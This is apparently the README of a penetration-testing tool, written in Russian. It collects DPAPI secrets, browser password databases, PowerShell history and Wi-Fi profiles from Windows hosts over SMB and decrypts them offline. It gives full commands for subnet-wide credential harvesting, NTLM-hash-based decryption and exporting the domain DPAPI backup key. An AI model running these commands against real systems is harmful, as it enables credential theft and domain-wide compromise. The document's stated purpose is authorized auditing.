# DPAPI Collector & Decryptor

Инструмент для авторизованного аудита Windows-инфраструктуры: собирает по SMB
файлы DPAPI и браузерных хранилищ, затем расшифровывает их офлайн.

> [!WARNING]
> Только для авторизованного тестирования. Запускайте инструмент лишь по
> письменной авторизации и в согласованном периметре. Сборщик не выполняет
> команды на хосте, но читает `Credentials`, `Protect`, `SYSTEM Protect` и
> историю PowerShell. `SYSTEM`/`SECURITY` hives при необходимости добавляются в
> loot вручную.


## Возможности

**Сборщик** (`dpapi_collector/`) — модуль NetExec:

- копирование файлов по SMB без выполнения команд на хосте;
- Credential Manager (`Credentials`, `Credentials_Local`, `Protect`);
- Firefox, Chrome, Edge, Opera, Opera GX, Yandex — все профили;
- PowerShell history (`ConsoleHost_history.txt`);
- Wi-Fi профили (`Wlansvc`) — только с `C$`;
- `SYSTEM Protect` (`S-1-5-18`).

**Расшифровщик** (`dpapi_collector_decrypt/`):

- Credential Manager (RDP, SMB, generic credentials);
- Chromium: legacy `v10` и `v20` App-Bound Encryption
  (Chrome / Edge / Opera / Opera GX);
- Firefox (`key4.db` / `key3.db`, мастер-пароль);
- Yandex Browser (dploot);
- PowerShell history;
- Wi-Fi `keyMaterial` (SYSTEM DPAPI);
- доменный backup key `.pvk` для CredMan / v10 / Yandex master key;
- пароль или NTLM-хэш пользователя.

## Требования

- Python 3.10+
- `impacket>=0.12.0` — `impacket-dpapi` и `LSASecrets.perSecretCallback`
- `pycryptodomex` (`Cryptodome`) — DPAPI/AES
- `pyasn1` — Firefox `key4.db`
- `cryptography` — v20 (AES-GCM / ChaCha20)
- `dploot` — Yandex
- `python-registry` — v20 и Wi-Fi `keyMaterial`
- `smbclient` из Samba — fallback для заблокированных файлов в сборщике
- NetExec — для запуска сборщика

## Установка

```bash
git clone https://github.com/redsqlab/dpapi-tool.git dpapi-tool
cd dpapi-tool

python3 -m venv .venv
source .venv/bin/activate
python3 -m pip install -r dpapi_collector_decrypt/requirements.txt

# для fallback-скачивания заблокированных файлов
sudo apt install smbclient

# NetExec, если ещё не установлен (Kali / pipx)
sudo apt install netexec || pipx install netexec

# установить модуль сборщика в NetExec
mkdir -p ~/.nxc/modules
cp dpapi_collector/dpapi_collector.py ~/.nxc/modules/
```

`check_dependencies()` проверяет весь список зависимостей сразу, даже если
выбран один модуль (`-modules credman`).

## Быстрый старт

1. Собрать данные:

   ```bash
   netexec smb 10.0.0.0/24 -u USER -p 'PASSWORD' \
       -M dpapi_collector -o OUT=/path/to/collected
   ```

2. Для v20 и Wi-Fi положить `SYSTEM`/`SECURITY` hives:

   ```text
   /path/to/collected/<IP>/Windows/System32/config/SYSTEM
   /path/to/collected/<IP>/Windows/System32/config/SECURITY
   ```

3. Расшифровать:

   ```bash
   cd dpapi_collector_decrypt
   python3 dpapi_collector_decrypt.py 'USER:PASSWORD' -loot /path/to/collected
   ```

Результаты (`dpapi_collector_decrypt_result_*.txt` и `log_*.txt`) создаются
в текущем рабочем каталоге.

## Сборщик

Модуль NetExec. Сохраняет файлы в структуре, повторяющей Windows:

```text
<OUT>/<IP>/Users/<User>/AppData/...
<OUT>/<IP>/Windows/System32/...
```

### Параметры модуля (`-o KEY=VALUE`)

| Ключ | По умолчанию | Что делает |
|---|---|---|
| `OUT` | `~/.nxc/collected` | Куда сохранять собранные данные |
| `CREDMAN` | `true` | Собирать `Credentials`, `Credentials_Local`, `Protect` |
| `BROWSERS` | `true` | Собирать Firefox, Chrome, Edge, Opera, Opera GX, Yandex |
| `POWERSHELL` | `true` | Собирать `ConsoleHost_history.txt` для каждого профиля |
| `WIFI` | `true` | Собирать Wi-Fi профили (`Wlansvc`), только с `C$` |

### Примеры

```bash
# Всё по умолчанию
netexec smb 10.0.0.0/24 -u USER -p 'PASSWORD' \
    -M dpapi_collector -o OUT=/path/to/collected

# Только CredMan
netexec smb 10.0.0.0/24 -u USER -p 'PASSWORD' \
    -M dpapi_collector -o OUT=/path/to/collected \
    BROWSERS=false POWERSHELL=false WIFI=false

# Только браузеры
netexec smb 10.0.0.0/24 -u USER -p 'PASSWORD' \
    -M dpapi_collector -o OUT=/path/to/collected \
    CREDMAN=false POWERSHELL=false WIFI=false

# Один хост с подробным выводом и fallback smbclient
netexec smb 10.0.0.10 -u USER -p 'PASSWORD' \
    -M dpapi_collector -o OUT=/path/to/collected --debug
```

### Что собирается

- **CredMan**: `AppData/Roaming/Microsoft/Credentials`,
  `AppData/Local/Microsoft/Credentials`, `AppData/Roaming/Microsoft/Protect/<SID>`.
- **Firefox**: `logins.json`, `key4.db`, `key3.db`, `signons.sqlite`,
  `prefs.js` — все профили.
- **Chrome / Edge**: `Local State`, `Default/Login Data`, `Profile N/Login Data`.
- **Opera / Opera GX**: `Local State`, `Login Data` в корне профиля,
  `Default/Login Data`, `Profile N/Login Data`.
- **Yandex**: `Local State`, `Default/Ya Passman Data`,
  `Profile N/Ya Passman Data`.
- **SQLite sidecars**: для `Login Data`, `key4.db`, `key3.db`,
  `signons.sqlite` и `Ya Passman Data` дополнительно копируются
  `-wal`, `-shm` и `-journal`, если они есть.
- **PowerShell history**: `ConsoleHost_history.txt` — для каждого профиля.
- **Wi-Fi**: `ProgramData/Microsoft/Wlansvc/Profiles/Interfaces/<guid>/*.xml` —
  только с `C$`; через `ADMIN$` эти пути недоступны.
- **SYSTEM Protect**: `Windows/System32/Microsoft/Protect/S-1-5-18/`.

`SYSTEM` и `SECURITY` hives **не собираются**. Они нужны для v20 и Wi-Fi
`keyMaterial`; положите их вручную в
`<collected>/<IP>/Windows/System32/config/`.

## Расшифровщик

```bash
cd dpapi_collector_decrypt
python3 dpapi_collector_decrypt.py 'USER:PASSWORD' -loot /path/to/collected
```

### Аргументы

| Аргумент | Описание |
|---|---|
| `target` | `User:Password` (логин — буквы/цифры/`-_.`, пароль может содержать `:`) или `User:NTHASH` |
| `-creds` | файл с кредами |
| `-loot` | каталог сбора (по умолчанию `./collected`) |
| `-modules` | список модулей через запятую (по умолчанию — все) |
| `-master-password` | мастер-пароль Firefox (если установлен) |
| `--debug` | подробный вывод, включая raw `impacket`/`dploot` output |
| `-j`, `--jobs` | число потоков (по умолчанию `min(4, CPU)`; `1` — последовательно) |

### Модули

| Модуль | Алиасы | Что делает |
|---|---|---|
| `credman` | — | Credential Manager (RDP, SMB, generic) |
| `chromium` | `chrome`, `edge`, `opera`, `operagx` | Chrome / Edge / Opera / Opera GX (v10 + v20) |
| `firefox` | — | Firefox (`key4.db` / `key3.db`) |
| `powershell_history` | — | `ConsoleHost_history.txt` |
| `wifi` | — | Wi-Fi `keyMaterial` (SYSTEM DPAPI) |
| `yandex` | — | Yandex Browser |

### Примеры

```bash
# пароль
python3 dpapi_collector_decrypt.py 'USER:PASSWORD' -loot /path/to/collected

# NTLM-хэш
python3 dpapi_collector_decrypt.py 'USER:c6348d21ace879592a88746e31a5440e' \
    -loot /path/to/collected

# несколько пользователей из файла
python3 dpapi_collector_decrypt.py -creds creds.txt -loot /path/to/collected

# только Chromium-браузеры
python3 dpapi_collector_decrypt.py 'USER:PASSWORD' \
    -loot /path/to/collected -modules chromium

# только CredMan
python3 dpapi_collector_decrypt.py 'USER:PASSWORD' \
    -loot /path/to/collected -modules credman

# Firefox с мастер-паролем
python3 dpapi_collector_decrypt.py 'USER:PASSWORD' \
    -loot /path/to/collected -modules firefox \
    -master-password 'MASTER_PASSWORD'

# 8 потоков
python3 dpapi_collector_decrypt.py 'USER:PASSWORD' \
    -loot /path/to/collected -j 8
```

Задачи `(пользователь, модуль)` по умолчанию выполняются в несколько потоков
(`-j`). Порядок строк в консоли, логе и result-файле может быть
недетерминированным; для последовательного порядка используйте `-j 1`.

## Форматы кредов

Одна учётная запись на строку. Поддерживаются два формата:

```text
login:password
login:NTHASH
```

Правила:

- логин: буквы (включая латиницу и кириллицу), цифры, `-`, `_`, `.`;
  `DOMAIN\User`, `user@domain`, пробелы и другие символы отклоняются;
- разделитель — **первый** `:`; всё после него считается секретом;
- пароль может содержать `:` (`User:pa:ss` → пароль `pa:ss`);
- если секрет — ровно 32 hex-символа, это NTHASH;
- если 32 hex-символа подряд встречаются **где угодно** внутри пароля
  (включая `User:pa<32hex>` и старый `User:LMHASH:NTHASH`), строка
  отклоняется;
- пустые строки и строки, начинающиеся с `#`, игнорируются;
- невалидная строка выводится в консоль целиком, затем скрипт завершается
  с кодом `1` и **не запускает модули**.

Пример:

```text
User:userpassword
User2:c6348d21ace879592a88746e31a5440e
```

Для позиционного `target` при ошибке выводится `Could not parse target: ...`.

### Фильтрация по пользователям

Утилита обрабатывает все каталоги `<loot>/<IP>/Users/*` и сопоставляет их
с логинами из кредов (регистронезависимо):

- `User` совпадает с `User` и с `User.TEST`, `User.TEST.LOCAL` (папка
  начинается с `User.`) — так покрываются доменные профили;
- `User.TEST` совпадает с `User.TEST` и `User.TEST.LOCAL`, но не с `User`;
- `admin` не совпадает с `administrator` (подстрочный матчинг не используется).

## v20 / App-Bound Encryption

Chrome 127+ (и совместимые браузеры) хранят пароли как `v20`
(`os_crypt.app_bound_encrypted_key` в `Local State`). Для расшифровки нужны:

- пароль или NTLM-хэш пользователя;
- `SYSTEM` и `SECURITY` hives;
- `SYSTEM Protect` (`Windows/System32/Microsoft/Protect/S-1-5-18/`).

`flag=1/2` (AES-GCM / ChaCha20 с захардкоженным ключом) расшифровываются
офлайн. `flag=3` (CNG-wrapped, обычно TPM) **офлайн не расшифровывается**:
нужен живой CNG/KSP на машине.

```text
v20 failed: App-Bound key is CNG-wrapped (flag=3).
Offline decryption is impossible without the live CNG/KSP key.
```

`.pvk` для v20 не используется — нужен именно пароль/хэш пользователя.

## Доменный backup key (`.pvk`)

`.pvk` — доменный backup-ключ DPAPI. Когда доменный пользователь создаёт
master key, Windows шифрует его копию публичным ключом домена. Приватная
часть (`.pvk`) хранится на контроллере домена и доступна администраторам.

С `.pvk` можно расшифровать master key любого доменного пользователя, не зная
его пароля.

### Как получить

Нужны права администратора домена (или доступ к DC):

```bash
impacket-dpapi backupkeys \
    -t EXAMPLE/admin:'PASSWORD'@dc.example.com --export
```

Команда создаст файл `G$BCKUPKEY_*.pvk` в текущем каталоге.

> [!WARNING]
> `.pvk` — ключ ко всем DPAPI-секретам домена. Не коммитьте его в Git,
> не храните рядом с loot и передавайте только по защищённому каналу.

### Как применить

Скрипт сам ищет `.pvk` в каталоге `-loot` (шаблоны `**/*.pvk` и
`**/G$BCKUPKEY_*`):

```text
<loot>/G$BCKUPKEY_*.pvk
```

Затем запустите дешифратор:

```bash
python3 dpapi_collector_decrypt.py 'USER:PASSWORD' -loot /path/to/collected
```

Скрипт сначала пробует `.pvk` для каждого master key. Если `.pvk` подошёл,
пароль пользователя для этого master key не нужен. Но `target` или `-creds`
всё равно обязателен: без кредов скрипт завершится с `No credentials provided`.

### Ограничения `.pvk`

- работает только для доменных пользователей; для локальных учётных записей
  backup-ключа нет;
- **не используется** для v20 (App-Bound Encryption);
- **не используется** для Wi-Fi `keyMaterial` (нужны `SYSTEM`/`SECURITY` hives
  и `SYSTEM Protect`);
- **не используется** для Firefox (`key4.db` / `key3.db`, PBKDF2 / 3DES);
- может расшифровать master key Yandex, но не заменяет пароль для финального
  `local_encryptor_data`;
- подходит для CredMan, legacy `v10` в Chrome/Edge/Opera/Opera GX и Yandex
  master key.

## Результаты

Каждый запуск создаёт в **текущем рабочем каталоге** два файла:

- `dpapi_collector_decrypt_log_<YYYYMMDD_HHMMSS>.txt` — полный лог без цветов;
- `dpapi_collector_decrypt_result_<YYYYMMDD_HHMMSS>.txt` — найденные креды:

```text
[<IP>] [<User>] [<module>] <target> | <username> | <password>
```

### v20: `App-Bound key is CNG-wrapped (flag=3)`

Офлайн-расшифровка невозможна без живого CNG/KSP (обычно TPM).

### Заблокированные файлы браузера

Сборщик открывает файлы с
`FILE_SHARE_READ | FILE_SHARE_WRITE | FILE_SHARE_DELETE`, поэтому читает
`Login Data`, `key4.db` и другие SQLite-файлы, даже когда браузер держит их
открытыми. Если файл всё равно не скачался, сборщик пытается использовать
Samba `smbclient` при `STATUS_SHARING_VIOLATION` / `STATUS_LOCK_NOT_GRANTED`.
Это именно `smbclient` из пакета Samba, **не** `impacket-smbclient`; при его
отсутствии fallback не сработает.

Для диагностики запустите сборщик с `--debug` и проверьте строки
`[download_file]`: там видно, был ли `getFile` отклонён и что ответил
`smbclient`. Если `Local State` собрался, а `Login Data` — нет, это обычно
означает, что файл удерживается браузером; обновление impacket и установка
`smbclient` решают большинство таких случаев. Fallback передаёт креды в
аргументах процесса и в debug-логе (`--debug`) — учитывайте это на
многопользовательских машинах.

## Безопасность и обработка данных

- запускайте только по письменной авторизации, с согласованным scope и окном
  работ;
- чтение `Credentials`, `Protect`, `SYSTEM Protect` и истории PowerShell
  может фиксироваться аудитом и EDR.

Правила сообщения об уязвимостях и ограничения по данным — в
[SECURITY.md](SECURITY.md).

## Ограничения

- сборщик **не** собирает `SYSTEM`/`SECURITY` hives — их нужно добавлять
  вручную для v20 и Wi-Fi;
- v20 с `flag=3` (CNG/TPM) офлайн не расшифровывается;
- Firefox с мастер-паролем требует `-master-password`;
- `powershell_history` выводит все строки истории, а не только секреты;
- fallback `smbclient` передаёт креды в аргументах процесса и в debug-логе;
- log/result создаются с правами по умолчанию — выставляйте `0600` вручную;
- требуется `impacket>=0.12.0`;
- `modules/core/firefox_core.py` основан на GPLv3-проекте
  `firefox_decrypt` — см. [NOTICE.md](NOTICE.md).



## Disclaimer

Инструмент предоставляется «как есть», без гарантий. Автор не несёт
ответственности за использование вне авторизованного периметра. Перед
запуском убедитесь, что у вас есть письменное разрешение на тестирование.


